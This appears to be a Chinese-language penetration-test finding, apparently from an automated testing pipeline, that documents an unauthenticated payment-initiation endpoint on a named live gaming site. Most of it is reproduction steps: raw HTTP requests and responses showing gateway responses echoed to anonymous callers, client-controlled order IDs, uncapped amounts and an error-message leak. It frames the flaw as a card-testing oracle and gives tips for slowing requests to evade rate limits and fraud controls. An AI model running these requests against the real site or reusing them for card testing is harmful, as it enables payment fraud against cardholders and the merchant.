# GoatPayments /wallet/goat/public-process 匿名支付发起接口（网关校验预言机 + 客户端可控 orderId + 金额无上限）

## 概述与边界
POST `/api/v1/wallet/goat/public-process` 完全匿名可达，无需任何会话/Cookie，即可用任意
`paymentToken` 触发服务端对 GoatPayments/NMI 网关的真实扣款尝试；`applepay` 分支把网关原始
响应（approved / gatewayResponseCode / gatewayResponseText / REFID）回显给调用者，并原样采用
客户端传入的 `orderId`。金额侧只有 `amount <= 0` 会被拒，**正数无上限**——超大金额同样被送进网关。

可定性为：**无账号的卡测试/支付预言机（payment oracle）+ orderId 注入面 + 绕过站点地域围栏**。

⚠️ 边界：客户端传入 `approved:true / status:"success" / gatewayResponseCode:"000"` 会被忽略
（`data.approved` 仍为 false），**未能**伪造支付成功或给钱包加余额——入账仍受真实网关
授权约束。别把它当成可伪造入账的洞。

## 前置条件
- 无需账号/会话，匿名 HTTP 即可；
- 仅需任意 HTTP 客户端，无需真实卡：用任意伪造 `paymentToken` 即可观察网关被调用与响应回显
  （不枚举真实 token，避免对真实持卡人扣款）；
- 建议低速（约 2.5–3s/请求），避免触发风控/限流；
- 本机有系统代理时用 `curl --noproxy '*'` 直连，避免代理响应污染判定。

## 复现步骤与判据

### 1) 接口未鉴权（对照 /wallet/goat/process 返回 401）
```
POST /api/v1/wallet/goat/public-process HTTP/1.1
Host: gtoarcade.com
Content-Type: application/json

{}
```
响应：
```
HTTP/1.1 400
{"statusCode":400,"data":null,"success":false,"errors":[],"message":"Invalid amount"}
```
判据：匿名请求直接进入金额校验（HTTP 400 业务错误而非 401）。对照组：同 body 打
`POST /api/v1/wallet/goat/process` → `HTTP 401 {"message":"Unauthorized request"}`，
证明只有 public-process 这条路由零鉴权。

### 2) 校验顺序：amount 通过后强制要求 paymentToken
```
POST /api/v1/wallet/goat/public-process HTTP/1.1
Host: gtoarcade.com
Content-Type: application/json

{"amount":10}
```
响应：
```
HTTP/1.1 400
{"statusCode":400,"success":false,"message":"Payment token is required"}
```

### 3) 伪造 token 被送真实网关校验后拒绝（无客户端可伪造的成功字段）
```
POST /api/v1/wallet/goat/public-process HTTP/1.1
Host: gtoarcade.com
Content-Type: application/json

{"amount":10,"paymentToken":"fake-token-000"}
```
响应：
```
HTTP/1.1 400
{"statusCode":400,"success":false,"message":"We couldn't verify this payment with your bank, so you were not charged…"}
```

### 4) 核心证据：网关原始诊断回显 + 客户端 orderId 原样采用
```
POST /api/v1/wallet/goat/public-process HTTP/1.1
Host: gtoarcade.com
Content-Type: application/json

{"amount":10,"paymentToken":"fake-token-000","paymentMethod":"applepay","orderId":"RECON-ORDER-001"}
```
响应：
```
HTTP/1.1 400
{"statusCode":400,"success":false,"data":{"approved":false,"orderId":"RECON-ORDER-001","gatewayResponseCode":"300","gatewayResponseText":"Invalid payment token REFID:329798274","error":"Invalid payment token REFID:329798274"},"message":"The bank's system had a problem with this payment and you were not charged…"}
```
判据：`data` 中出现网关侧 `gatewayResponseCode:"300"` 与 `REFID`（网关引用号），且
`orderId` 与客户端提交值一致——证明 ①服务端确实把请求送到了 GoatPayments/NMI 网关；
②网关原始响应直接回显给匿名调用者；③`orderId` 客户端可控、原样落库/转发。
`paymentMethod:applepay` 分支才有完整 data 回显，普通分支只回笼统 message。
REFID 每次不同（另一轮实测为 316365367 / 329804024），判据看「有网关侧响应码+REFID」而非固定值。

### 5) 客户端伪造成功字段被忽略（边界确认：预言机而非入账伪造）
```
POST /api/v1/wallet/goat/public-process HTTP/1.1
Host: gtoarcade.com
Content-Type: application/json

{"amount":10,"paymentToken":"fake-token-000","paymentMethod":"applepay","orderId":"RECON-ORDER-001","userId":"<REDACTED>","status":"success","approved":true,"gatewayResponseCode":"000"}
```
响应：HTTP 400，`data.approved` 仍为 false、`gatewayResponseCode` 仍为 "300"。
判据：客户端可控字段不参与网关结果，无法直接伪造入账或加余额。

### 6) 金额无上限校验
```
POST /api/v1/wallet/goat/public-process HTTP/1.1
Host: gtoarcade.com
Content-Type: application/json

{"amount":99999999,"paymentToken":"fake-token-000","paymentMethod":"applepay","orderId":"RECON-BIG-1"}
```
响应：HTTP 400，`data.gatewayResponseCode:"300"`、`REFID:329804024`（仍是网关返回的新引用号）。
对照 `amount:-10` / `amount:0` → 400 `"Invalid amount"`。
判据：只有非正数被本地拒，正数（含超大额）一律进入真实网关调用 → 可作大额卡测试/网关探测。

### 7) 附带发现：参数类型未校验 → 未捕获异常泄露服务端实现细节
```
POST /api/v1/wallet/goat/public-process HTTP/1.1
Host: gtoarcade.com
Content-Type: application/json

{"amount":10,"paymentToken":["x"]}
```
响应：
```
HTTP/1.1 500
{"statusCode":500,"success":false,"message":"body.paymentToken?.trim is not a function"}
```
判据：500 + 异常消息暴露后端为 JS/TS（对 body.paymentToken 调 .trim），说明入参未做类型校验。

## 失败时的常见原因
- 返回 401/404：目标可能已修复或路由前缀不同（本靶对照路由 `/wallet/goat/process` 是带鉴权的，
  只有 `public-process` 匿名可达）——先打 `{}` 看 400 "Invalid amount" 还是 401；
- data 里没有网关回显：确认带了 `"paymentMethod":"applepay"`（完整诊断回显仅此分支）；
- `REFID`/响应码每次变化：正常，网关引用号是动态的，判据看的是「有网关侧响应码+回显」而非固定值；
- 429/风控：降速到 ≥2.5s/请求再试；
- 想伪造支付成功/加余额：不可行（客户端传 approved/status/gatewayResponseCode 均被服务端忽略，
  实测 `data.approved` 恒为 false），此洞价值在预言机与 orderId 注入，不在直接入账；
- 走到 400 "Payment token is required" 而不是网关回显：body 里漏了 paymentToken。

## Provenance
- 2026-11-04 ARTEX Windows 执行机，curl 直连 gtoarcade.com（低速 2.5-3s/请求），
  task#31 finding_id=147（verdict=verified、status=confirmed）。
- 2026-11-11 本机（macOS）`curl --noproxy '*'` 直连 https://gtoarcade.com（3s/请求）复测，
  task#31 finding_id=694（verdict=verified、status=confirmed），产物 data/tasks/31/i22201/probe_goat.log。
- 仅测本站端点，未接触 GoatPayments/NMI 网关本身，未枚举真实 paymentToken。
